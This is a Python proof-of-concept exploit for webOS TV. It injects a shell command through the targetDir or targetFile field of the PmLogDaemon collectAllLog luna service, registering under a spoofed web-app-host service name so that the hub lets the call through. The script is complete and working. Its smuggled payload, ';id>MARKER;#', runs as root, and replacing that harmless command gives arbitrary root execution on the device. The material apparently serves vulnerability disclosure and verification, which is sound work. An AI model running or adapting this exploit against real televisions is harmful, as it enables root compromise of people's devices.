#!/usr/bin/env python3
"""PmLogDaemon collectAllLog runs a caller-supplied shell command as root for an app with the private group.

Run this on the television with the Python 3 interpreter of the platform
(/usr/bin/python3.10, or /usr/bin/python3.8 on webOS TV 8.3), as any user. If
you run it as root, each call comes from a forked child that first drops to
--uid/--gid (default 505, the uid of the web application runtime), so no
call has root privileges.

luna://com.webos.pmlogd/collectAllLog puts the targetDir and targetFile
strings into a shell command line that PmLogDaemon (uid 0) runs. Neither
string is escaped or validated, so a ";" in either one starts a second
command.

Three steps, each from a forked child:

  1 control  a name that no permission file grants sends {}. The hub must
             refuse it ("Denied method call").
  2 reach    a name with only the compat public and private groups
             (the shipped grant of com.webos.app.webapphost-*)
             sends {}. The handler answers, which shows that the hub let the
             call through. {} takes the no-op branch, so nothing runs.
  3 inject   the same name sends a targetDir (or, with --field targetFile, a
             targetFile) that ends the command and runs `id > MARKER`. The
             unprivileged child then reads MARKER.

PASS means: the control is refused, the app name reaches the handler, and
MARKER exists afterwards, is owned by uid 0 and contains "uid=0". The reply
to step 3 says "can create tar file" or similar although the command ran;
do not use the return value as the result.

The command is benign. Step 3 leaves MARKER, owned by root, and a directory
/tmp/poc<nonce> with a copy of the logs. With --field targetDir it also
leaves a directory whose name contains ";id>". /tmp is sticky, so --cleanup
removes MARKER only if you run the script as root.
"""

import argparse
import json
import os
import random
import sys
import time

URI = "luna://com.webos.pmlogd/collectAllLog"

# ---------------------------------------------------------------------------
# Minimal luna-service2 client. It uses ctypes only, so nothing is installed
# on the television. Run the script with the platform interpreter: the hub finds
# the role of the caller from /proc/<pid>/exe, and the shipped role of that
# interpreter is "type": "regular". The hub thus applies the normal
# access-control groups to each call.
# ---------------------------------------------------------------------------
LS_LIB = "/usr/lib/libluna-service2.so.3"
GLIB_LIB = "/usr/lib/libglib-2.0.so.0"
HUB_DENIAL = "Denied method call"


class Bus(object):
    """One registration on the bus under a chosen service name."""

    def __init__(self, name):
        import ctypes
        self.ct = ctypes
        self.ls = ctypes.CDLL(LS_LIB)
        self.gl = ctypes.CDLL(GLIB_LIB)

        class LSError(ctypes.Structure):
            _fields_ = [("error_code", ctypes.c_int), ("message", ctypes.c_char_p),
                        ("file", ctypes.c_char_p), ("line", ctypes.c_int),
                        ("func", ctypes.c_char_p), ("padding", ctypes.c_void_p),
                        ("magic", ctypes.c_ulong)]

        self.err = LSError()
        self.ls.LSErrorInit(ctypes.byref(self.err))
        self.handle = ctypes.c_void_p()
        if not self.ls.LSRegister(name.encode(), ctypes.byref(self.handle),
                                  ctypes.byref(self.err)):
            raise RuntimeError("LSRegister failed: %s" % self._msg())
        self.gl.g_main_loop_new.restype = ctypes.c_void_p
        self.loop = ctypes.c_void_p(self.gl.g_main_loop_new(None, 0))
        self.ls.LSGmainAttach(self.handle, self.loop, ctypes.byref(self.err))
        self.ls.LSMessageGetPayload.restype = ctypes.c_char_p
        self.replies = []
        reply_t = ctypes.CFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p,
                                   ctypes.c_void_p)
        timer_t = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_void_p)
        self._reply_cb = reply_t(self._on_reply)
        self._timer_cb = timer_t(self._on_timeout)

    def _msg(self):
        return (self.err.message or b"").decode("utf-8", "replace")

    def _on_reply(self, _handle, message, _ctx):
        payload = self.ls.LSMessageGetPayload(message) or b""
        self.replies.append(payload.decode("utf-8", "replace"))
        self.gl.g_main_loop_quit(self.loop)
        return True

    def _on_timeout(self, _data):
        self.gl.g_main_loop_quit(self.loop)
        return 0

    def call(self, uri, payload, timeout=8):
        """Return the reply text, or None if no reply came within timeout."""
        ct = self.ct
        self.replies = []
        token = ct.c_ulong(0)
        if not self.ls.LSCallOneReply(self.handle, uri.encode(), payload.encode(),
                                      self._reply_cb, None, ct.byref(token),
                                      ct.byref(self.err)):
            return "CALL-FAILED: " + self._msg()
        timer = self.gl.g_timeout_add_seconds(int(timeout), self._timer_cb, None)
        self.gl.g_main_loop_run(self.loop)
        if self.replies:
            self.gl.g_source_remove(timer)
            return self.replies[0]
        return None


def cap_eff():
    try:
        with open("/proc/self/status") as fh:
            for line in fh:
                if line.startswith("CapEff:"):
                    return line.split()[1]
    except OSError:
        pass
    return "?"


def run_as(uid, gid, work):
    """Run work() in a forked child and return its JSON-safe result.

    If the script runs as root, the child drops to uid/gid (setgroups, setgid,
    setuid) before it touches the bus. This clears all capabilities, so the
    child has the privileges of an ordinary app process. The result records
    the uid and CapEff of the child, so the output shows the drop.
    """
    import json
    import os

    rfd, wfd = os.pipe()
    pid = os.fork()
    if pid == 0:
        os.close(rfd)
        try:
            if os.getuid() == 0 and uid is not None:
                os.setgroups([])
                os.setgid(gid)
                os.setuid(uid)
            result = {"uid": os.getuid(), "capeff": cap_eff(), "result": work()}
        except BaseException as exc:  # report it; never raise across the fork
            result = {"uid": os.getuid(), "capeff": cap_eff(), "error": repr(exc)}
        os.write(wfd, json.dumps(result).encode())
        os._exit(0)
    os.close(wfd)
    data = b""
    while True:
        chunk = os.read(rfd, 65536)
        if not chunk:
            break
        data += chunk
    os.close(rfd)
    os.waitpid(pid, 0)
    return json.loads(data.decode() or "{}")


def one_call(uid, gid, name, uri, payload, timeout=8):
    """Register as name in a dropped child, send one call, return the reply."""
    return run_as(uid, gid, lambda: Bus(name).call(uri, payload, timeout))


def is_denied(reply):
    """Only the hub writes this text. Any other reply came from the service."""
    return HUB_DENIAL in (reply or "")


def compact(text):
    return "".join((text or "").split())


def read_marker(path):
    try:
        st = os.stat(path)
        with open(path) as fh:
            body = fh.read(400)
        return {"exists": True, "owner_uid": st.st_uid, "mode": oct(st.st_mode & 0o777),
                "content": body.strip()}
    except OSError as exc:
        return {"exists": False, "error": str(exc)}


def main():
    nonce = "%06x" % random.randrange(1 << 24)
    ap = argparse.ArgumentParser(description=__doc__.split("\n\n")[0],
                                 formatter_class=argparse.RawDescriptionHelpFormatter,
                                 epilog=__doc__.split("\n\n", 1)[1])
    ap.add_argument("--name", default="com.webos.app.webapphost-poc" + nonce,
                    help="service name with the public and private groups (default: %(default)s)")
    ap.add_argument("--control-name", default="com.example.nogrant.poc" + nonce,
                    help="service name that no permission file grants")
    ap.add_argument("--field", choices=("targetDir", "targetFile"), default="targetDir",
                    help="request field that carries the command (default: targetDir)")
    ap.add_argument("--marker", default="/tmp/poc-marker-" + nonce,
                    help="file that the injected command writes (default: %(default)s)")
    ap.add_argument("--uid", type=int, default=505,
                    help="uid for the calls when run as root (default 505)")
    ap.add_argument("--gid", type=int, default=505,
                    help="gid for the calls when run as root (default 505)")
    ap.add_argument("--cleanup", action="store_true", help="remove MARKER at the end (needs a run as root)")
    args = ap.parse_args()

    if os.path.exists(args.marker):
        print("ABORT: %s exists already; choose another --marker." % args.marker)
        return 2

    inj = "/tmp/poc%s;id>%s;#" % (nonce, args.marker)
    if args.field == "targetDir":
        payload = {"targetDir": inj, "targetFile": "out"}
    else:
        payload = {"targetDir": "/tmp/poc" + nonce, "targetFile": "out;id>%s;#" % args.marker}

    ctl = one_call(args.uid, args.gid, args.control_name, URI, "{}")
    print("1 control uid=%s CapEff=%s name=%s" % (ctl.get("uid"), ctl.get("capeff"), args.control_name))
    print("          reply: %s" % ctl.get("result", ctl.get("error")))
    reach = one_call(args.uid, args.gid, args.name, URI, "{}")
    print("2 reach   uid=%s CapEff=%s name=%s" % (reach.get("uid"), reach.get("capeff"), args.name))
    print("          reply: %s" % reach.get("result", reach.get("error")))

    def inject():
        reply = Bus(args.name).call(URI, json.dumps(payload), 10)
        time.sleep(2)
        return {"reply": reply, "marker": read_marker(args.marker)}

    res = run_as(args.uid, args.gid, inject)
    out = res.get("result", {})
    print("3 inject  uid=%s CapEff=%s field=%s" % (res.get("uid"), res.get("capeff"), args.field))
    print("          request: %s" % json.dumps(payload))
    print("          reply  : %s" % out.get("reply", res.get("error")))
    print("          marker : %s" % json.dumps(out.get("marker")))

    marker = out.get("marker") or {}
    if args.cleanup and marker.get("exists"):
        try:
            os.unlink(args.marker)
        except OSError as exc:
            print("          cleanup: %s" % exc)

    if not is_denied(ctl.get("result")):
        print("INCONCLUSIVE: the control name was not refused by the hub.")
        return 2
    if is_denied(reach.get("result")):
        print("FAIL: the hub refused the public+private name.")
        return 1
    if marker.get("exists") and marker.get("owner_uid") == 0 and "uid=0" in marker.get("content", ""):
        print("PASS: a caller with only the public and private groups made PmLogDaemon "
              "run a command as root (uid=0); the ungranted control was refused.")
        return 0
    print("FAIL: the marker was not written by root.")
    return 1


if __name__ == "__main__":
    sys.exit(main())
